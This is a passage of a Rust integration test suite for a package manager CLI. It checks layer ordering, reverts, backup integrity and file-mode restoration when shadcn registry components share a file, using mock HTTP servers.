        lpm(&p).args(["remove", "@t/a"]).assert().success();
        lpm(&p).args(["remove", "@t/b"]).assert().success();
        assert_eq!(p.read_file(mp), "// EXEC\n");
        let restored_mode = std::fs::metadata(p.path().join(mp))
            .unwrap()
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(
            restored_mode, 0o755,
            "self-same Overwrite(U->U) splice in remove must preserve user's 0o755 mode"
        );
    }
}

#[tokio::test]
async fn shadcn_backfill_mixed_reverts_dead_branches_create_scale_exec_mode_and_coowner_dry_run() {
    use sha2::{Digest as _, Sha256};

    let to_hex = |bytes: &[u8]| -> String { bytes.iter().map(|b| format!("{b:02x}")).collect() };
    let sha256_str = |s: &str| -> String {
        let mut hasher = Sha256::new();
        hasher.update(s.as_bytes());
        format!("sha256-{}", to_hex(&hasher.finalize()))
    };
    let backup_rel = |pkg: &str, manifest_path: &str| -> String {
        let mut hasher = Sha256::new();
        hasher.update(pkg.as_bytes());
        hasher.update([0]);
        hasher.update(manifest_path.as_bytes());
        format!(
            ".lpm/added-source-backups/{}.bak",
            to_hex(&hasher.finalize())
        )
    };

    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/top.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "top",
            "type": "registry:ui",
            "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// TOP\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    let mp = "src/components/ui/shared.tsx";
    let make_ow = |p: &TempProject, pkg: &str, bak: &str, inst: &str, layer: Option<u64>| {
        p.write_file(&backup_rel(pkg, mp), bak);
        let mut file_obj = json!({
            "source": "shared.tsx",
            "digest": sha256_str(inst),
            "action": "overwrite",
            "originalDigest": sha256_str(bak)
        });
        if let Some(l) = layer {
            file_obj["layer"] = json!(l);
        }
        json!({ "version": "1.0.0", "files": { mp: file_obj } })
    };
    let make_cr = |inst: &str, layer: Option<u64>| {
        let mut file_obj = json!({
            "source": "shared.tsx",
            "digest": sha256_str(inst),
            "action": "create"
        });
        if let Some(l) = layer {
            file_obj["layer"] = json!(l);
        }
        json!({ "version": "1.0.0", "files": { mp: file_obj } })
    };

    // Part A: Co-created Creates merge when a cycle returns to their digest.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// A\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 3,
                "packages": {
                    "pa": make_cr("// A\n", None),
                    "pb": make_cr("// A\n", None),
                    "pc": make_ow(&p, "pc", "// A\n", "// B\n", None),
                    "pd": make_ow(&p, "pd", "// B\n", "// A\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["pa"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(st["packages"]["pb"]["files"][mp]["layer"].as_u64(), Some(1));
        lpm(&p).args(["remove", "@t/top"]).assert().success();
        lpm(&p).args(["remove", "pb"]).assert().success();
        assert_eq!(
            p.read_file(mp),
            "// A\n",
            "removing co-owner pb must preserve file for pa/pc/pd"
        );
    }

    // Part B: Mixed-layer manual reverts (tail + prefix), minimal bridge + tail, contiguous cycle, and start-digest hint.
    {
        // B1: Tail revert to B and to A on p1(Create A)@1 -> p2(A->B) -> p3(B->C).
        for disk_bytes in ["// B\n", "// A\n"] {
            let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
            write_shadcn_project_configs(
                &p,
                json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
            );
            p.write_file(mp, disk_bytes);
            p.write_file(
                "lpm-sources.json",
                &serde_json::to_string_pretty(&json!({
                    "schemaVersion": 4,
                    "packages": {
                        "p1": make_cr("// A\n", Some(1)),
                        "p2": make_ow(&p, "p2", "// A\n", "// B\n", None),
                        "p3": make_ow(&p, "p3", "// B\n", "// C\n", None),
                    }
                }))
                .unwrap(),
            );
            lpm(&p)
                .args([
                    "add",
                    "@t/top",
                    "--force",
                    "--yes",
                    "--no-install-deps",
                    "--no-skills",
                ])
                .assert()
                .success();
            let st: serde_json::Value =
                serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
            let l = |k: &str| st["packages"][k]["files"][mp]["layer"].as_u64().unwrap();
            assert_eq!((l("p1"), l("p2"), l("p3"), l("@t/top")), (1, 2, 3, 4));
        }

        // B2: Prefix revert u0(U->X) -> u1(X->A) -> p1(A->B)@1 with disk=A.
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// A\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "u0": make_ow(&p, "u0", "// U\n", "// X\n", None),
                    "u1": make_ow(&p, "u1", "// X\n", "// A\n", None),
                    "p1": make_ow(&p, "p1", "// A\n", "// B\n", Some(1)),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        let l = |k: &str| st["packages"][k]["files"][mp]["layer"].as_u64().unwrap();
        assert_eq!((l("u0"), l("u1"), l("p1"), l("@t/top")), (1, 2, 3, 4));

        // B3: Minimal bridge + live tail: p0(U->A)@1, p1(B->C)@3, u0(A->B), u1(C->B), u2(B->A), disk=A.
        let p_b = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p_b,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p_b.write_file(mp, "// A\n");
        p_b.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p0": make_ow(&p_b, "p0", "// U\n", "// A\n", Some(1)),
                    "p1": make_ow(&p_b, "p1", "// B\n", "// C\n", Some(3)),
                    "u0": make_ow(&p_b, "u0", "// A\n", "// B\n", None),
                    "u1": make_ow(&p_b, "u1", "// C\n", "// B\n", None),
                    "u2": make_ow(&p_b, "u2", "// B\n", "// A\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p_b)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st_b: serde_json::Value =
            serde_json::from_str(&p_b.read_file("lpm-sources.json")).unwrap();
        let lb = |k: &str| st_b["packages"][k]["files"][mp]["layer"].as_u64().unwrap();
        assert_eq!(
            (
                lb("p0"),
                lb("u0"),
                lb("p1"),
                lb("u1"),
                lb("u2"),
                lb("@t/top")
            ),
            (1, 2, 3, 4, 5, 6)
        );

        // B4: Contiguous pinned boundary cycle: p(Create A)@1, q(A->B)@4, r(A->C), s(C->A), disk=B.
        let p_c = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p_c,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p_c.write_file(mp, "// B\n");
        p_c.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p": make_cr("// A\n", Some(1)),
                    "q": make_ow(&p_c, "q", "// A\n", "// B\n", Some(4)),
                    "r": make_ow(&p_c, "r", "// A\n", "// C\n", None),
                    "s": make_ow(&p_c, "s", "// C\n", "// A\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p_c)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st_c: serde_json::Value =
            serde_json::from_str(&p_c.read_file("lpm-sources.json")).unwrap();
        let lc = |k: &str| st_c["packages"][k]["files"][mp]["layer"].as_u64().unwrap();
        assert_eq!(
            (lc("p"), lc("r"), lc("s"), lc("q"), lc("@t/top")),
            (1, 2, 3, 4, 5)
        );

        // B5: Balanced cycle in Slot k honors start_digest from pinned[k-1] when disk is user-edited.
        let p_s = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p_s,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p_s.write_file(mp, "// USER_EDIT_E\n");
        p_s.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p": make_cr("// A\n", Some(1)),
                    "u-z": make_ow(&p_s, "u-z", "// A\n", "// B\n", None),
                    "u-a": make_ow(&p_s, "u-a", "// B\n", "// A\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p_s)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st_s: serde_json::Value =
            serde_json::from_str(&p_s.read_file("lpm-sources.json")).unwrap();
        let ls = |k: &str| st_s["packages"][k]["files"][mp]["layer"].as_u64().unwrap();
        assert_eq!((ls("p"), ls("u-z"), ls("u-a"), ls("@t/top")), (1, 2, 3, 4));
    }

    // Part C: Dead branch off acyclic live chain & rooted live cycle placed below live root.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// C\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 3,
                "packages": {
                    "a-root": make_ow(&p, "a-root", "// U\n", "// A\n", None),
                    "b-dead": make_ow(&p, "b-dead", "// A\n", "// D\n", None),
                    "c-dead": make_ow(&p, "c-dead", "// D\n", "// E\n", None),
                    "z-live": make_ow(&p, "z-live", "// A\n", "// C\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        for pkg in ["@t/top", "z-live", "a-root"] {
            lpm(&p).args(["remove", pkg]).assert().success();
        }
        assert_eq!(
            p.read_file(mp),
            "// U\n",
            "dead branch must not sandwich live chain a-root -> z-live"
        );
    }

    // Part D: O(N) Create-attachment scale guard (600 records: 150 Creates + 150 X_i->A + 150 A->B_i + 150 B_i->A).
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        let a_dig = sha256_str("// A\n");
        p.write_file(mp, "// A\n");
        let mut pkgs = serde_json::Map::new();
        for i in 0..150usize {
            let xi = sha256_str(&format!("// X-{i}\n"));
            let bi = sha256_str(&format!("// B-{i}\n"));
            pkgs.insert(
                format!("@s/c-{i:04}"),
                json!({
                    "version": "sha256:1111",
                    "source": {
                        "kind": "shadcn",
                        "url": format!("https://example.com/r/c-{i}.json"),
                        "itemDigest": "sha256:1111",
                        "itemName": format!("c-{i}")
                    },
                    "files": {
                        mp: { "source": "ui/shared.tsx", "digest": a_dig, "action": "create" }
                    }
                }),
            );
            pkgs.insert(
                format!("in-{i:04}"),
                json!({
                    "version": "1.0.0",
                    "files": {
                        mp: {
                            "source": "shared.tsx",
                            "digest": a_dig,
                            "action": "overwrite",
                            "originalDigest": xi
                        }
                    }
                }),
            );
            pkgs.insert(
                format!("out-{i:04}"),
                json!({
                    "version": "1.0.0",
                    "files": {
                        mp: {
                            "source": "shared.tsx",
                            "digest": bi,
                            "action": "overwrite",
                            "originalDigest": a_dig
                        }
                    }
                }),
            );
            pkgs.insert(
                format!("back-{i:04}"),
                json!({
                    "version": "1.0.0",
                    "files": {
                        mp: {
                            "source": "shared.tsx",
                            "digest": a_dig,
                            "action": "overwrite",
                            "originalDigest": bi
                        }
                    }
                }),
            );
        }
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({ "schemaVersion": 4, "packages": pkgs }))
                .unwrap(),
        );
        let start = std::time::Instant::now();
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let elapsed = start.elapsed();
        assert!(
            elapsed < std::time::Duration::from_secs(5),
            "600-record Create attachment + backfill took {elapsed:?} (expected O(N log N))"
        );
    }

    // Part E: Executable originalMode self-loop stays at layer 1 ahead of 0o644 self-loop & cycle.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// A\n");
        let mut r0 = make_ow(&p, "r0", "// A\n", "// A\n", None);
        r0["files"][mp]["originalMode"] = json!(0o755);
        let mut q1 = make_ow(&p, "q1", "// A\n", "// A\n", None);
        q1["files"][mp]["originalMode"] = json!(0o644);
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 3,
                "packages": {
                    "r0": r0,
                    "q1": q1,
                    "r1": make_ow(&p, "r1", "// A\n", "// B\n", None),
                    "r2": make_ow(&p, "r2", "// B\n", "// A\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st["packages"]["r0"]["files"][mp]["layer"].as_u64(),
            Some(1),
            "0o755 self-loop must land at layer 1 ahead of 0o644 self-loop and cycle"
        );
    }

    // Part F (case-insensitive fs): Dry-run validates tampered out-of-graph co-owner backup on case-only rename skip.
    let probe = TempProject::empty(r#"{"name":"probe","version":"1.0.0"}"#);
    probe.write_file("probe.txt", "1");
    if probe.path().join("PROBE.TXT").exists() {
        let a_files = std::sync::Arc::new(std::sync::Mutex::new(json!([
            { "path": "ui/shared.tsx", "type": "registry:ui", "content": "// A\n" }
        ])));
        let case_server = MockServer::start().await;
        {
            let f = a_files.clone();
            Mock::given(method("GET"))
                .and(path("/r/a.json"))
                .respond_with(move |_req: &wiremock::Request| {
                    ResponseTemplate::new(200).set_body_json(json!({
                        "name": "a",
                        "type": "registry:ui",
                        "files": f.lock().unwrap().clone()
                    }))
                })
                .mount(&case_server)
                .await;
        }
        Mock::given(method("GET"))
            .and(path("/r/b.json"))
            .respond_with(ResponseTemplate::new(200).set_body_json(json!({
                "name": "b",
                "type": "registry:ui",
                "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// A\n" }]
            })))
            .mount(&case_server)
            .await;
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", case_server.uri()) }),
        );
        p.write_file(mp, "// USER\n");
        lpm(&p)
            .args([
                "add",
                "@t/b",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&p)
            .args(["add", "@t/a", "--yes", "--no-install-deps", "--no-skills"])
            .assert()
            .success();
        p.write_file(&backup_rel("@t/b", mp), "// TAMPERED\n");
        *a_files.lock().unwrap() =
            json!([{ "path": "ui/Shared.tsx", "type": "registry:ui", "content": "// A\n" }]);
        let dry = lpm(&p)
            .args([
                "add",
                "@t/a",
                "--dry-run",
                "--json",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .output()
            .unwrap();
        let real = lpm(&p)
            .args(["add", "@t/a", "--yes", "--no-install-deps", "--no-skills"])
            .output()
            .unwrap();
        assert!(
            !dry.status.success(),
            "dry-run must reject tampered out-of-graph co-owner backup on case-only rename skip"
        );
        assert!(!real.status.success());
    }
}

#[tokio::test]
async fn shadcn_backfill_pass_ordering_live_create_scc_scale_modes_and_create_validation() {
    use sha2::{Digest, Sha256};

    let sha256_str = |s: &str| {
        let mut h = Sha256::new();
        h.update(s.as_bytes());
        format!("sha256-{}", hex::encode(h.finalize()))
    };
    let backup_rel = |pkg: &str, mp: &str| {
        let mut h = Sha256::new();
        h.update(pkg.as_bytes());
        h.update([0u8]);
        h.update(mp.as_bytes());
        format!(
            ".lpm/added-source-backups/{}.bak",
            hex::encode(h.finalize())
        )
    };
    let mp = "src/components/ui/shared.tsx";

    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/top.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "top",
            "type": "registry:ui",
            "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// TOP\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    let make_ow = |p: &TempProject, pkg: &str, bak: &str, inst: &str, layer: Option<u64>| {
        let brel = backup_rel(pkg, mp);
        p.write_file(&brel, bak);
        let mut entry = json!({
            "source": "shared.tsx",
            "digest": sha256_str(inst),
            "action": "overwrite",
            "originalDigest": sha256_str(bak),
        });
        if let Some(l) = layer {
            entry["layer"] = json!(l);
        }
        json!({ "version": "1.0.0", "files": { mp: entry } })
    };
    let make_cr = |inst: &str, layer: Option<u64>| {
        let mut entry = json!({
            "source": "shared.tsx",
            "digest": sha256_str(inst),
            "action": "create",
        });
        if let Some(l) = layer {
            entry["layer"] = json!(l);
        }
        json!({ "version": "1.0.0", "files": { mp: entry } })
    };

    // Part 1: Pass 2 reserves only a minimal shortest path so duplicate edges
    // remain available for the prefix feeding `pinned[0]`, restoring `U`.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// B\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "a": make_ow(&p, "a", "// U\n", "// A\n", None),
                    "b": make_ow(&p, "b", "// A\n", "// B\n", None),
                    "p": make_ow(&p, "p", "// B\n", "// A\n", Some(3)),
                    "x": make_ow(&p, "x", "// A\n", "// B\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        let la = st["packages"]["a"]["files"][mp]["layer"].as_u64().unwrap();
        let lb = st["packages"]["b"]["files"][mp]["layer"].as_u64().unwrap();
        let lp = st["packages"]["p"]["files"][mp]["layer"].as_u64().unwrap();
        let lx = st["packages"]["x"]["files"][mp]["layer"].as_u64().unwrap();
        assert_eq!(la, 1);
        assert_eq!(lp, 3);
        assert!((lb == 2 && lx == 4) || (lx == 2 && lb == 4));
        let top_ab = if lb == 4 { "b" } else { "x" };
        let pre_ab = if lb == 2 { "b" } else { "x" };
        for pkg in ["@t/top", top_ab, "p", pre_ab, "a"] {
            lpm(&p).args(["remove", pkg]).assert().success();
        }
        assert_eq!(p.read_file(mp), "// U\n");
        assert!(!p.file_exists("lpm-sources.json"));
    }

    // Part 2: Pass 5 `slot_k_live_tail` keeps recreated/disconnected on-disk
    // owners on top even when `pinned[k-1]` matches disk and Slot `k` is non-empty.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// A\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "a": make_cr("// A\n", Some(1)),
                    "b": make_ow(&p, "b", "// A\n", "// B\n", None),
                    "c": make_cr("// A\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["a"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(st["packages"]["b"]["files"][mp]["layer"].as_u64(), Some(2));
        assert_eq!(st["packages"]["c"]["files"][mp]["layer"].as_u64(), Some(3));
        for pkg in ["@t/top", "b", "a"] {
            lpm(&p).args(["remove", pkg]).assert().success();
        }
        assert_eq!(
            p.read_file(mp),
            "// A\n",
            "recreated Create owner `c` must remain intact when lower layers are removed"
        );
    }

    // Part 3: Pass 4a attaches cycles on intermediate Pass 1 bridge vertices AND
    // contiguous interior cycles visiting `pinned[0].backup_digest` into Slot `s`.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// D\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p0": make_cr("// A\n", Some(1)),
                    "u0": make_ow(&p, "u0", "// A\n", "// B\n", None),
                    "u1": make_ow(&p, "u1", "// B\n", "// X\n", None),
                    "u2": make_ow(&p, "u2", "// X\n", "// B\n", None),
                    "u3": make_ow(&p, "u3", "// B\n", "// C\n", None),
                    "p1": make_ow(&p, "p1", "// C\n", "// D\n", Some(6)),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["p0"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(st["packages"]["u0"]["files"][mp]["layer"].as_u64(), Some(2));
        assert_eq!(st["packages"]["u1"]["files"][mp]["layer"].as_u64(), Some(3));
        assert_eq!(st["packages"]["u2"]["files"][mp]["layer"].as_u64(), Some(4));
        assert_eq!(st["packages"]["u3"]["files"][mp]["layer"].as_u64(), Some(5));
        assert_eq!(st["packages"]["p1"]["files"][mp]["layer"].as_u64(), Some(6));
    }

    // Part 4: Post-`pinned[0]@1` reverted cyclic tails stay in Slot `k`, Pass 4b
    // never steals live Pass 5 producers, and balanced Eulerian Slot `k` cycles
    // start from `pinned[k-1].installed_digest` on manual reverts.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// B\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p1": make_ow(&p, "p1", "// U\n", "// A\n", Some(1)),
                    "u1": make_ow(&p, "u1", "// A\n", "// B\n", None),
                    "u2": make_ow(&p, "u2", "// B\n", "// U\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        let mut cyc: Vec<u64> = ["p1", "u1", "u2"]
            .into_iter()
            .map(|k| st["packages"][k]["files"][mp]["layer"].as_u64().unwrap())
            .collect();
        cyc.sort_unstable();
        assert_eq!(cyc, vec![1, 2, 3]);
        assert_eq!(
            st["packages"]["@t/top"]["files"][mp]["layer"].as_u64(),
            Some(4)
        );
    }
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// D\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p0": make_cr("// A\n", Some(1)),
                    "p1": make_ow(&p, "p1", "// M\n", "// N\n", Some(2)),
                    "u1": make_ow(&p, "u1", "// A\n", "// D\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        let l_p0 = st["packages"]["p0"]["files"][mp]["layer"].as_u64().unwrap();
        let l_u1 = st["packages"]["u1"]["files"][mp]["layer"].as_u64().unwrap();
        assert!(l_p0 < l_u1, "p0 (Create A) must precede u1 (A->D): {st}");
        assert_eq!(l_u1, 3);
    }
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// B\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p0": make_cr("// A\n", Some(1)),
                    "u1": make_ow(&p, "u1", "// A\n", "// B\n", None),
                    "u2": make_ow(&p, "u2", "// B\n", "// A\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st["packages"]["@t/top"]["files"][mp]["layer"].as_u64(),
            Some(4)
        );
        for pkg in ["p0", "u1", "u2"] {
            assert!(st["packages"][pkg]["files"][mp]["layer"].as_u64().is_some());
        }
    }

    // Part 5: Mixed-layer file with cycle + extra Create re-derives valid layers.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// A\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p1": make_cr("// A\n", Some(1)),
                    "p2": make_ow(&p, "p2", "// A\n", "// B\n", Some(2)),
                    "p3": make_ow(&p, "p3", "// B\n", "// A\n", Some(3)),
                    "p4": make_ow(&p, "p4", "// A\n", "// C\n", Some(4)),
                    "p5": make_cr("// A\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        for pkg in ["p1", "p2", "p3", "p4", "p5", "@t/top"] {
            assert!(st["packages"][pkg]["files"][mp]["layer"].as_u64().is_some());
        }
    }

    // Part 6: Dead branch reachable from a live `Create` is never hoisted below that `Create`.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// C\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 3,
                "packages": {
                    "g0": make_cr("// B\n", None),
                    "x1": make_ow(&p, "x1", "// B\n", "// A\n", None),
                    "y2": make_ow(&p, "y2", "// B\n", "// C\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["g0"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(st["packages"]["x1"]["files"][mp]["layer"].as_u64(), Some(2));
        assert_eq!(st["packages"]["y2"]["files"][mp]["layer"].as_u64(), Some(3));
        for pkg in ["@t/top", "y2", "x1", "g0"] {
            lpm(&p).args(["remove", pkg]).assert().success();
        }
        assert!(!p.file_exists(mp));
        assert!(!p.file_exists("lpm-sources.json"));
    }

    // Part 7: Non-default `originalMode` (0o755 / 0o600) self-loop splicing works
    // after preceding dead units and never shifts already-pinned layers.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// A\n");
        let mut r0 = make_ow(&p, "r0", "// A\n", "// A\n", None);
        r0["files"][mp]["originalMode"] = json!(0o600);
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 3,
                "packages": {
                    "dead": make_ow(&p, "dead", "// X\n", "// Y\n", None),
                    "r0": r0,
                    "r1": make_ow(&p, "r1", "// A\n", "// B\n", None),
                    "r2": make_ow(&p, "r2", "// B\n", "// A\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
